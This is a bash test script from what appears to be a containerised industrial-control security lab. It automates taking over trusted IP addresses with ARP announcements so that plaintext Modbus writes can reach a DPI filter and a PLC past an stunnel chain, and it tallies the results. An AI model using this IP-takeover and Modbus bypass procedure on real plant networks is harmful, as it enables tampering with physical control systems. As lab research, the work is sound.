#!/usr/bin/env bash
# Phase 2.8 bypass test: the internal legs (stunnel-server -> DPI -> PLC) are
# plaintext and trusted by IP on a shared L2 segment. Test whether the attacker
# can take over a trusted IP (add it + gratuitous ARP) and reach the plaintext leg:
#   A) take over stunnel-server IP 172.20.0.5 -> connect DPI 172.20.0.2:502 plaintext
#   B) take over DPI IP 172.20.0.2            -> connect PLC 172.20.0.10:502 plaintext
# "reached" = a valid Modbus write-response (echo) came back from the target.
# n=10 each. Raw per-trial logs under figdata11/p28_chain/bypass/.
# Requires the chained stack to be up (setup_chain.sh). Attacker-side only; cleans up.
set -u
cd ~/ics-mitm-lab || exit 1
OUT=figdata11/p28_chain/bypass; mkdir -p "$OUT"
CSV="$OUT/bypass.csv"
N=${N:-10}
ATKC=ics-mitm-lab-attacker-1
echo "scenario,trial,result,detail" > "$CSV"

docker cp analysis/phase2/chain28/bypass_probe.py "$ATKC:/tmp/bypass_probe.py"

cleanup(){
  # drop any taken-over IPs and re-announce the true owners' ARP
  docker exec "$ATKC" sh -c '
    ip addr del 172.20.0.5/24 dev eth0 2>/dev/null
    ip addr del 172.20.0.2/24 dev eth0 2>/dev/null
    python3 - <<PY 2>/dev/null
from scapy.all import ARP, Ether, srp, send, getmacbyip
# force everyone to re-learn the real owners by asking for them
for ip in ("172.20.0.5","172.20.0.2"):
    try: getmacbyip(ip)
    except Exception: pass
PY
    true'
  echo "[cleanup] attacker IPs removed, ARP left to re-converge"
}
trap cleanup EXIT

run_scenario(){  # name steal_ip target_ip
  local NAME="$1" STEAL="$2" TGT="$3"
  echo "=== $NAME: take over $STEAL, reach $TGT:502 plaintext (n=$N) ==="
  docker exec "$ATKC" sh -c "ip addr add ${STEAL}/24 dev eth0 2>/dev/null; true"
  for t in $(seq 1 "$N"); do
    # (re)announce the stolen IP at the attacker MAC, then probe from that source
    line=$(docker exec "$ATKC" python3 /tmp/bypass_probe.py "$STEAL" "$TGT" 2>&1)
    res=$(echo "$line" | grep -o 'RESULT=[a-z]*' | cut -d= -f2)
    det=$(echo "$line" | grep -o 'detail=[^ ]*' | cut -d= -f2-)
    echo "$NAME,$t,${res:-err},${det:-na}" | tee -a "$CSV"
  done
  docker exec "$ATKC" sh -c "ip addr del ${STEAL}/24 dev eth0 2>/dev/null; true"
}

run_scenario "takeover_stunnel_to_dpi" 172.20.0.5 172.20.0.2
run_scenario "takeover_dpi_to_plc"     172.20.0.2 172.20.0.10

echo; echo "===== BYPASS SUMMARY ====="
for s in takeover_stunnel_to_dpi takeover_dpi_to_plc; do
  r=$(awk -F, -v k="$s" '$1==k&&$3=="reached"{c++}END{print c+0}' "$CSV")
  echo "  $s: reached $r/$N"
done
echo "raw: $CSV"
